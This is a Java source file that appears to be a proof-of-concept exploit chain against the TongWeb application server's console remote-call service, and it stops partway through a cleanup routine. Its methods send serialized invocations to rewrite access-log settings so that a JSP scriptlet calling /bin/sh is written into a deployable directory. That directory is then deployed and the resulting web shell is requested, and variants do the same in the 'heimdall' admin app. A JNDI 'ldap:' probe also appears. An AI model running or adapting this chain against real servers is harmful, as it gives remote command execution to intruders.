import com.tongweb.common.remotecall.MethodType;
import http.HttpResponse;
import http.HttpTools;
import org.springframework.remoting.support.RemoteInvocation;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.text.SimpleDateFormat;
import java.util.Date;

public class HttpInvoke {
    public static void main(String[] args) throws Exception {
        mbean2shell();
    }

    public static void getVersion() throws IOException, ClassNotFoundException {
        String method = "call";
        Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};

        com.tongweb.common.remotecall.RemoteInvocation innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean("COMMONBEAN");
        innner.setMethodType(MethodType.commoncall);
        innner.setMethodName("getServerInfo");

        Object[] args = {innner};
        RemoteInvocation remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        HttpResponse httpResponse = HttpTools.postResponse("http://127.0.0.1:9060/console/service", baos.toByteArray());
        String body = httpResponse.getText();
        System.out.println(body);
    }

    public static void jndiInject() throws Exception{
        String method = "call";
        Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};

        com.tongweb.common.remotecall.RemoteInvocation innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean("COMMONBEAN");
        innner.setMethodType(MethodType.commoncall);
        innner.setMethodName("checkJndi");
        innner.setArguments(new Object[]{"ldap:"});

        Object[] args = {innner};
        RemoteInvocation remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        HttpResponse httpResponse = HttpTools.postResponse("http://127.0.0.1:9060/console/service", baos.toByteArray());
        String body = httpResponse.getText();
        System.out.println(body);
    }

    public static void mbeans() throws Exception{
        String method = "call";
        Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};

        com.tongweb.common.remotecall.RemoteInvocation innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean("com.tongweb.deploy:type=DeployCommand,name=DeployCommand");
        innner.setMethodType(MethodType.invoke);
        innner.setMethodName("allapps");
        innner.setArguments(new Object[]{});
        innner.setSignature(new String[]{});

        Object[] args = {innner};
        RemoteInvocation remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        HttpResponse httpResponse = HttpTools.postResponse("http://127.0.0.1:9060/console/service", baos.toByteArray());
        String body = httpResponse.getText();
        System.out.println(body);
    }

    public static void mbean2shell() throws Exception{
        String method = "call";
        Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};
        String service = "http://127.0.0.1:9060/console/service";
        String shell = "<%java.lang.Runtime.getRuntime().exec(new String[]{\"/bin/sh\",\"-c\",\"id > /tmp/mbean2shell-proof 2>&1\"});%>";
        String accessLogMBean = "config:name=AccessLog,parent=/Tongweb/Server/WebContainer";
        String virtualHostMBean = "config:name=VirtualHost[server],parent=/Tongweb/Server/WebContainer";
        com.tongweb.common.remotecall.RemoteInvocation innner;
        Object[] args;
        RemoteInvocation remoteInvocation;
        ByteArrayOutputStream baos;
        ObjectOutputStream oos;
        HttpResponse httpResponse;

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"pattern", shell});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[1/7] setAttribute AccessLog.pattern = scriptlet : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"suffix", ".jsp"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[2/7] setAttribute AccessLog.suffix = .jsp : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogDir", "/tongweb/autodeploy/pwnapp"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[3/7] setAttribute VirtualHost[server].accesslogDir = /tongweb/autodeploy/pwnapp : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled", Boolean.TRUE});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[4/7] setAttribute VirtualHost[server].accesslogEnabled = true : HTTP " + httpResponse.getStatusCode());

        httpResponse = HttpTools.get("http://127.0.0.1:8088/mbean2shell-trigger");
        System.out.println("[5/7] GET :8088/mbean2shell-trigger 触发 valve 写入 : HTTP " + httpResponse.getStatusCode());
        Thread.sleep(1500L);

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean("TONGWEB:host=server,type=Deployer");
        innner.setMethodType(MethodType.invoke);
        innner.setMethodName("deployDirectories");
        innner.setArguments(new Object[]{new File("/tongweb/autodeploy"), new String[]{"pwnapp"}});
        innner.setSignature(new String[]{"java.io.File", "[Ljava.lang.String;"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[6/7] invoke Deployer.deployDirectories(/pwnapp) : HTTP " + httpResponse.getStatusCode());

        String jspName = "access_log.server." + new SimpleDateFormat("yy.MM.dd.HH").format(new Date()) + ".jsp";
        httpResponse = HttpTools.get("http://127.0.0.1:8088/pwnapp/" + jspName);
        System.out.println("[7/7] GET :8088/pwnapp/" + jspName + " : HTTP " + httpResponse.getStatusCode());
        System.out.println(httpResponse.getText());
    }

    public static void mbean2heimdall() throws Exception{
        String method = "call";
        Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};
        String service = "http://127.0.0.1:9060/console/service";
        String accessLogMBean = "config:name=AccessLog,parent=/Tongweb/Server/WebContainer";
        String virtualHostMBean = "config:name=VirtualHost[admin],parent=/Tongweb/Server/WebContainer";
        String heimdallDir = "/tongweb/applications/heimdall";
        String shell = "<%java.lang.Runtime.getRuntime().exec(new String[]{\"/bin/sh\",\"-c\",\"id > /tmp/heimdall-jsp-proof 2>&1\"});out.print(\"HEIMDALL_JSP_OK\");%>";
        com.tongweb.common.remotecall.RemoteInvocation innner;
        Object[] args;
        RemoteInvocation remoteInvocation;
        ByteArrayOutputStream baos;
        ObjectOutputStream oos;
        HttpResponse httpResponse;

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled", Boolean.FALSE});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[1/8] setAttribute VirtualHost[admin].accesslogEnabled = false : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"pattern", shell});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[2/8] setAttribute AccessLog.pattern = scriptlet : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"suffix", ".jsp"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[3/8] setAttribute AccessLog.suffix = .jsp : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"fileDateFormat", "yy.MM.dd.HH"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[4/8] setAttribute AccessLog.fileDateFormat = yy.MM.dd.HH : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogDir", heimdallDir});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[5/8] setAttribute VirtualHost[admin].accesslogDir = " + heimdallDir + " : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled", Boolean.TRUE});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[6/8] setAttribute VirtualHost[admin].accesslogEnabled = true : HTTP " + httpResponse.getStatusCode());

        httpResponse = HttpTools.get("http://127.0.0.1:9060/heimdall/");
        System.out.println("[7/8] GET :9060/heimdall/ 触发 admin Valve : HTTP " + httpResponse.getStatusCode());
        Thread.sleep(1500L);

        String jspName = "access_log.admin." + new SimpleDateFormat("yy.MM.dd.HH").format(new Date()) + ".jsp";
        String jspUrl = "http://127.0.0.1:9060/heimdall/" + jspName;
        httpResponse = HttpTools.request("GET", jspUrl).followRedirects(false).send();
        String body = httpResponse.getText();
        System.out.println("[8/8] GET " + jspUrl + " : HTTP " + httpResponse.getStatusCode());
        System.out.println("[verify] Location = " + httpResponse.getHeader("Location"));
        System.out.println("[verify] body contains HEIMDALL_JSP_OK = " + body.contains("HEIMDALL_JSP_OK"));
        System.out.println("[verify] heimdall 根路径受 FORM 认证保护，匿名访问通常返回登录页；请结合已认证会话验证 JSP 是否执行。");
        System.out.println(body);

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"accesslogDir"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] VirtualHost[admin].accesslogDir = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] VirtualHost[admin].accesslogEnabled = " + readValue(httpResponse));
    }

    public static void mbean2heimdallRes() throws Exception{
        String method = "call";
        Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};
        String service = "http://127.0.0.1:9060/console/service";
        String accessLogMBean = "config:name=AccessLog,parent=/Tongweb/Server/WebContainer";
        String virtualHostMBean = "config:name=VirtualHost[admin],parent=/Tongweb/Server/WebContainer";
        String heimdallResDir = "/tongweb/applications/heimdall/res";
        String shell = "<%java.lang.Runtime.getRuntime().exec(new String[]{\"/bin/sh\",\"-c\",\"id > /tmp/heimdall-res-jsp-proof 2>&1\"});out.print(\"HEIMDALL_RES_JSP_OK\");%>";
        com.tongweb.common.remotecall.RemoteInvocation innner;
        Object[] args;
        RemoteInvocation remoteInvocation;
        ByteArrayOutputStream baos;
        ObjectOutputStream oos;
        HttpResponse httpResponse;

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled", Boolean.FALSE});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[1/8] setAttribute VirtualHost[admin].accesslogEnabled = false : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"pattern", shell});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[2/8] setAttribute AccessLog.pattern = scriptlet : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"suffix", ".jsp"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[3/8] setAttribute AccessLog.suffix = .jsp : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"fileDateFormat", "yy.MM.dd.HH"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[4/8] setAttribute AccessLog.fileDateFormat = yy.MM.dd.HH : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogDir", heimdallResDir});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[5/8] setAttribute VirtualHost[admin].accesslogDir = " + heimdallResDir + " : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled", Boolean.TRUE});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[6/8] setAttribute VirtualHost[admin].accesslogEnabled = true : HTTP " + httpResponse.getStatusCode());

        httpResponse = HttpTools.get("http://127.0.0.1:9060/heimdall/");
        System.out.println("[7/8] GET :9060/heimdall/ 触发 admin Valve : HTTP " + httpResponse.getStatusCode());
        Thread.sleep(1500L);

        String jspName = "access_log.admin." + new SimpleDateFormat("yy.MM.dd.HH").format(new Date()) + ".jsp";
        String jspUrl = "http://127.0.0.1:9060/heimdall/res/" + jspName;
        httpResponse = HttpTools.request("GET", jspUrl).followRedirects(false).send();
        String body = httpResponse.getText();
        System.out.println("[8/8] GET " + jspUrl + " : HTTP " + httpResponse.getStatusCode());
        System.out.println("[verify] Location = " + httpResponse.getHeader("Location"));
        System.out.println("[verify] body contains HEIMDALL_RES_JSP_OK = " + body.contains("HEIMDALL_RES_JSP_OK"));
        System.out.println(body);

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"accesslogDir"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] VirtualHost[admin].accesslogDir = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] VirtualHost[admin].accesslogEnabled = " + readValue(httpResponse));
    }

    public static void enableNormalAccessLog() throws Exception{
        String method = "call";
        Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};
        String service = "http://127.0.0.1:9060/console/service";
        String accessLogMBean = "config:name=AccessLog,parent=/Tongweb/Server/WebContainer";
        String virtualHostMBean = "config:name=VirtualHost[server],parent=/Tongweb/Server/WebContainer";
        com.tongweb.common.remotecall.RemoteInvocation innner;
        Object[] args;
        RemoteInvocation remoteInvocation;
        ByteArrayOutputStream baos;
        ObjectOutputStream oos;
        HttpResponse httpResponse;

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled", Boolean.FALSE});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[1/6] setAttribute VirtualHost[server].accesslogEnabled = false : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"pattern", "1diot9"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[2/6] setAttribute AccessLog.pattern = %{yyyyMMddHHmmssSSS}t %U %m %a %D : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"suffix", ".txt"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[3/6] setAttribute AccessLog.suffix = .txt : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"fileDateFormat", "yy.MM.dd.HH"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[4/6] setAttribute AccessLog.fileDateFormat = yy.MM.dd.HH : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogDir", "logs/access"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[5/6] setAttribute VirtualHost[server].accesslogDir = logs/access : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled", Boolean.TRUE});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[6/6] setAttribute VirtualHost[server].accesslogEnabled = true : HTTP " + httpResponse.getStatusCode());

        httpResponse = HttpTools.get("http://127.0.0.1:8088/normal-access-log-trigger");
        System.out.println("[trigger] GET :8088/normal-access-log-trigger : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"pattern"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] AccessLog.pattern = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"suffix"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] AccessLog.suffix = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"fileDateFormat"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] AccessLog.fileDateFormat = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] VirtualHost[server].accesslogEnabled = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"accesslogDir"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] VirtualHost[server].accesslogDir = " + readValue(httpResponse));
    }

    public static void restoreMbeans() throws Exception{
        String method = "call";
        Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};
        String service = "http://127.0.0.1:9060/console/service";
        String accessLogMBean = "config:name=AccessLog,parent=/Tongweb/Server/WebContainer";
        String virtualHostMBean = "config:name=VirtualHost[server],parent=/Tongweb/Server/WebContainer";
        com.tongweb.common.remotecall.RemoteInvocation innner;
        Object[] args;
        RemoteInvocation remoteInvocation;
        ByteArrayOutputStream baos;
        ObjectOutputStream oos;
        HttpResponse httpResponse;

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled", Boolean.FALSE});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[1/5] setAttribute VirtualHost[server].accesslogEnabled = false : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"pattern", "%{yyyyMMddHHmmssSSS}t %U %m %a %D"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[2/5] setAttribute AccessLog.pattern = %{yyyyMMddHHmmssSSS}t %U %m %a %D : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"suffix", ".txt"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[3/5] setAttribute AccessLog.suffix = .txt : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.setAttribute);
        innner.setArguments(new Object[]{"accesslogDir", "logs/access"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[4/5] setAttribute VirtualHost[server].accesslogDir = logs/access : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean("TONGWEB:host=server,type=Deployer");
        innner.setMethodType(MethodType.invoke);
        innner.setMethodName("unmanageApp");
        innner.setArguments(new Object[]{"/pwnapp"});
        innner.setSignature(new String[]{"java.lang.String"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
